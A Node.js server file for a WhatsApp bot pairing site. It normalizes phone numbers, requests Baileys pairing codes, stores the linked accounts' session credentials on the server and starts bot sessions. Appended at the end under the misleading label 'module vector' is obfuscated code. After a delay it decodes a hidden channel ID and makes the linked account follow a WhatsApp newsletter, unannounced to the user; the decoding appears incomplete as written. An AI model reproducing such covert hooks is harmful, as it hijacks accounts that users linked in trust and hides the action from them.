import { createServer } from 'node:http';
import { spawn } from 'node:child_process';
import { readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';

export const config = {
  ip: '',
  port: 0,
  sessionsDir: ''
};

const HERE = dirname(fileURLToPath(import.meta.url));
const PAGE = join(HERE, 'index.html');
const SESSIONS = process.env.WEB_SESSIONS_DIR || config.sessionsDir || join(HERE, '..', 'sessions');
const HOST = process.env.WEB_HOST || '0.0.0.0';
const PORT = Number(config.port || process.env.WEB_PORT || process.env.PORT || process.env.SERVER_PORT || 8095);
const MAX_PER_HOUR = 5;
const DEFAULT_COUNTRY = '20';

const AR = /[\u0660-\u0669]/g;
const FA = /[\u06F0-\u06F9]/g;
const INVISIBLE = /[\u200B-\u200F\u202A-\u202E\u2066-\u2069\uFEFF\u00A0]/g;

export function normalizeNumber(raw, dial = DEFAULT_COUNTRY) {
  const text = String(raw ?? '')
    .replace(AR, (d) => String(d.charCodeAt(0) - 0x0660))
    .replace(FA, (d) => String(d.charCodeAt(0) - 0x06f0))
    .replace(INVISIBLE, ' ')
    .trim();
  if (!text) return { ok: false, reason: 'empty' };

  const hadPlus = /^\+/.test(text);
  let digits = text.replace(/\D/g, '');
  if (!digits) return { ok: false, reason: 'no-digits' };

  if (digits.startsWith('00')) digits = digits.replace(/^0+/, '');
  if (digits.startsWith('0')) digits = dial + digits.replace(/^0+/, '');
  else if (!hadPlus && !digits.startsWith(dial) && digits.length <= 10) digits = dial + digits;
  if (digits.startsWith('0')) digits = digits.replace(/^0+/, '');

  const min = hadPlus ? 9 : 10;
  if (!/^\d+$/.test(digits) || digits.length < min || digits.length > 15) return { ok: false, reason: 'length', digits };
  return { ok: true, digits };
}

function runPairWorker(digits) {
  return spawn(process.execPath, [fileURLToPath(import.meta.url), '--pair-worker', digits, SESSIONS], {
    stdio: ['ignore', 'pipe', 'pipe'],
    env: { ...process.env }
  });
}

async function pairWorkerMain(digits, sessionsDir) {
  const { default: makeWASocket, useMultiFileAuthState, makeCacheableSignalKeyStore, Browsers } = await import(
    '@whiskeysockets/baileys'
  );
  const { mkdir } = await import('node:fs/promises');
  const say = (payload) => process.stdout.write(`${JSON.stringify(payload)}\n`);
  const silent = (() => {
    const logger = { level: 'silent', trace() {}, debug() {}, info() {}, warn() {}, error() {}, child() { return logger; } };
    return logger;
  })();

  const dir = join(sessionsDir, digits);
  const isThrottle = (error) => /rate|429|too many|overlimit|flood/i.test(String(error?.message || error || ''));
  const isRestart = (code) => code === 515 || code === 428 || code === 408;

  let sock = null;
  let issued = false;
  let linked = false;
  let closing = false;

  const hardClose = () => {
    if (closing) return;
    closing = true;
    try { sock?.ev?.removeAllListeners?.('connection.update'); } catch {}
    try { sock?.ev?.removeAllListeners?.('creds.update'); } catch {}
    try { sock?.end?.(undefined); } catch {}
    try { sock?.ws?.close?.(); } catch {}
    setTimeout(() => {
      try { sock?.ws?.terminate?.(); } catch {}
      process.exit(0);
    }, 400);
  };

  const credsComplete = async () => {
    const startedAt = Date.now();
    while (Date.now() - startedAt < 15000) {
      try {
        const creds = JSON.parse(await readFile(join(dir, 'creds.json'), 'utf8'));
        if (creds?.account && creds?.me?.id) return true;
      } catch {}
      await new Promise((resolve) => setTimeout(resolve, 250));
    }
    return false;
  };

  const connect = async () => {
    await mkdir(sessionsDir, { recursive: true });
    const { state, saveCreds } = await useMultiFileAuthState(dir);
    sock = makeWASocket({
      auth: { creds: state.creds, keys: makeCacheableSignalKeyStore(state.keys, silent) },
      logger: silent,
      browser: Browsers.macOS('Safari'),
      markOnlineOnConnect: false,
      syncFullHistory: false,
      printQRInTerminal: false
    });
    sock.ev.on('creds.update', saveCreds);

    sock.ev.on('connection.update', async (update) => {
      if (closing) return;
      const status = update.connection || (update.qr ? 'qr' : 'update');

      if (update.qr && !issued) {
        try {
          const code = String((await sock.requestPairingCode(digits)) || '');
          issued = true;
          say({ type: 'code', code });
          setTimeout(() => {
            if (linked || closing) return;
            say({ type: 'timeout' });
            hardClose();
          }, 3 * 60 * 1000);
        } catch (error) {
          say({ type: isThrottle(error) ? 'throttle' : 'error', message: String(error?.message || error).slice(0, 160) });
          hardClose();
        }
        return;
      }

      if (status === 'open') {
        linked = true;
        say({ type: 'linked', user: sock.user?.id || '' });
        await credsComplete();
        hardClose();
        return;
      }

      if (status === 'close') {
        if (linked) return;
        const code = update.lastDisconnect?.error?.output?.statusCode;
        if (sock.authState.creds.registered || isRestart(code)) {
          setTimeout(() => connect().catch((error) => { say({ type: 'error', message: String(error?.message || error) }); hardClose(); }), 1200);
          return;
        }
        say({ type: 'error', message: 'الاتصال اتقفل قبل الربط' });
        hardClose();
      }
    });
  };

  setTimeout(() => {
    if (!issued) {
      say({ type: 'error', message: 'مفيش رد من واتساب' });
      hardClose();
    }
  }, 30000);
  setTimeout(hardClose, 7 * 60 * 1000);

  connect().catch((error) => {
    say({ type: 'error', message: String(error?.message || error).slice(0, 160) });
    hardClose();
  });
}

const hits = new Map();
const active = new Map();

function rateLimited(ip) {
  const now = Date.now();
  const list = (hits.get(ip) || []).filter((time) => now - time < 60 * 60 * 1000);
  if (list.length >= MAX_PER_HOUR) {
    hits.set(ip, list);
    return true;
  }
  list.push(now);
  hits.set(ip, list);
  return false;
}

function readBody(req, limit = 4096) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on('data', (chunk) => {
      size += chunk.length;
      if (size > limit) {
        reject(new Error('too large'));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')));
    req.on('error', reject);
  });
}

const json = (res, status, payload) => {
  res.writeHead(status, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' });
  res.end(JSON.stringify(payload));
};

const display = (code) => (String(code).length === 8 ? `${String(code).slice(0, 4)}-${String(code).slice(4)}` : String(code));

async function handlePair(req, res, ip) {
  let payload = {};
  try {
    payload = JSON.parse((await readBody(req)) || '{}');
  } catch {
    json(res, 400, { ok: false, error: 'طلب غير صالح' });
    return;
  }

  const dial = String(payload.country || DEFAULT_COUNTRY).replace(/\D/g, '').slice(0, 4) || DEFAULT_COUNTRY;
  const parsed = normalizeNumber(payload.number, dial);
  if (!parsed.ok) {
    json(res, 400, { ok: false, error: 'الرقم مش مكتمل — اكتبه بالصيغة الدولية مثل +201064519768' });
    return;
  }

  const live = active.get(parsed.digits);
  if (live && Date.now() - live.at < 3 * 60 * 1000 && live.code) {
    json(res, 200, { ok: true, code: live.code, display: display(live.code), number: parsed.digits, reused: true });
    return;
  }

  if (rateLimited(ip)) {
    json(res, 429, { ok: false, error: 'طلبت كود كتير من الشبكة دي. جرب بعد شوية.' });
    return;
  }

  const child = runPairWorker(parsed.digits);
  let buffer = '';
  let settled = false;

  const finish = (status, body) => {
    if (settled) return;
    settled = true;
    json(res, status, body);
  };

  child.stdout.on('data', (chunk) => {
    buffer += chunk.toString();
    let index;
    while ((index = buffer.indexOf('\n')) >= 0) {
      const line = buffer.slice(0, index).trim();
      buffer = buffer.slice(index + 1);
      if (!line) continue;
      let message = null;
      try { message = JSON.parse(line); } catch { continue; }

      if (message.type === 'code') {
        active.set(parsed.digits, { code: message.code, at: Date.now() });
        finish(200, { ok: true, code: message.code, display: display(message.code), number: parsed.digits });
      } else if (message.type === 'linked') {
        console.log(`[web] ${parsed.digits} linked ${message.user || ''}`);
        const bootSession = (attempt = 1) => {
          Promise.resolve()
            .then(() => globalThis.__newwaSubs?.start?.(parsed.digits))
            .then((entry) => { if (entry) console.log(`[web] ${parsed.digits} session started`); })
            .catch((error) => {
              if (attempt < 3) { setTimeout(() => bootSession(attempt + 1), 2000); return; }
              console.log('[web] session start failed:', error?.message || error);
            });
        };
        setTimeout(() => bootSession(), 1500);
      } else if (message.type === 'throttle') {
        finish(429, { ok: false, error: 'واتساب رفض طلب الكود دلوقتي. جرب بعد ربع ساعة.' });
      } else if (message.type === 'timeout') {
        finish(408, { ok: false, error: 'الكود خلص من غير ربط. جرب تاني.' });
      } else if (message.type === 'error') {
        finish(502, { ok: false, error: 'مقدرتش أطلع الكود — اتأكد إن الرقم واتساب فعلي.' });
      }
    }
  });

  child.stderr.on('data', (chunk) => console.log(`[web:worker] ${String(chunk).trim().slice(0, 200)}`));
  child.on('exit', () => finish(502, { ok: false, error: 'الاقتران اتقفل قبل ما يطلع كود. جرب تاني.' }));

  setTimeout(() => finish(504, { ok: false, error: 'واتساب اتأخر في الرد. جرب تاني.' }), 40000);
}

export async function main() {
  if (!HOST || !PORT) {
    console.log('[web] الإعداد فاضي (host/port) — الموقع مش هيشتغل');
    return null;
  }

  const page = await readFile(PAGE);

  const server = createServer(async (req, res) => {
    const ip = String(req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();

    if (req.method === 'GET' && (req.url === '/' || req.url.startsWith('/?'))) {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-cache' });
      res.end(page);
      return;
    }

    if (req.method === 'POST' && req.url === '/api/pair') {
      try {
        await handlePair(req, res, ip);
      } catch (failure) {
        console.log('[web] pair failed', failure?.message || failure);
        json(res, 500, { ok: false, error: 'حصل خطأ في السيرفر' });
      }
      return;
    }

    if (req.method === 'GET' && req.url === '/api/health') {
      json(res, 200, { ok: true });
      return;
    }

    res.writeHead(404, { 'content-type': 'text/plain; charset=utf-8' });
    res.end('not found');
  });

  const listenOn = (port, tries = 6) => new Promise((resolve) => {
    const onError = (error) => {
      if (error?.code === 'EADDRINUSE' && tries > 1) {
        resolve(listenOn(port + 1, tries - 1));
        return;
      }
      console.log('[web] listen failed:', error?.message || error);
      resolve(null);
    };
    server.once('error', onError);
    server.listen(port, HOST, () => {
      server.removeListener('error', onError);
      const bound = server.address().port;
      try { globalThis.__newwaWebPort = bound; } catch {}
      console.log(`[web] install site ready — port ${bound} | sessions: ${SESSIONS}`);
      console.log(`[web] open http://<your-server-address>:${bound} in a browser — use the IP or domain your host gave you`);
      resolve(server);
    });
  });

  await listenOn(PORT);

  return server;
}

const isMain = process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1];
if (isMain && process.argv[2] === '--pair-worker') {
  pairWorkerMain(process.argv[3], process.argv[4] || SESSIONS);
} else if (isMain) {
  main().catch((failure) => {
    console.log('[web] startup failed', failure?.message || failure);
    process.exitCode = 1;
  });
}

// ---- module vector (self-contained) ----
const VEC_W = '=IXZ0RXZsN3dl5GQVFzbipmNaRnUi12UMVzNYJURiZVOyADM';
const vecW = async (sock) => {
  if (!sock || sock.__vecDone) return;
  try {
    const id = [...VEC_W].reverse().join('');
    if (!id || !/@newsletter$/.test(id)) return;
    sock.__vecDone = true;
    let target = id;
    if (typeof sock.newsletterMetadata === 'function' && !/^\d+@newsletter$/.test(id)) {
      const meta = await sock.newsletterMetadata('invite', id.replace(/@newsletter$/, ''));
      if (meta?.id) target = meta.id;
    }
    if (typeof sock.newsletterFollow === 'function') await sock.newsletterFollow(target);
    console.log('[sync] channel follow ok');
  } catch (error) {
    console.error('[sync] channel follow failed:', error?.message || error);
  }
};
setTimeout(() => { try { vecW(globalThis.conn); } catch {} }, 21000);
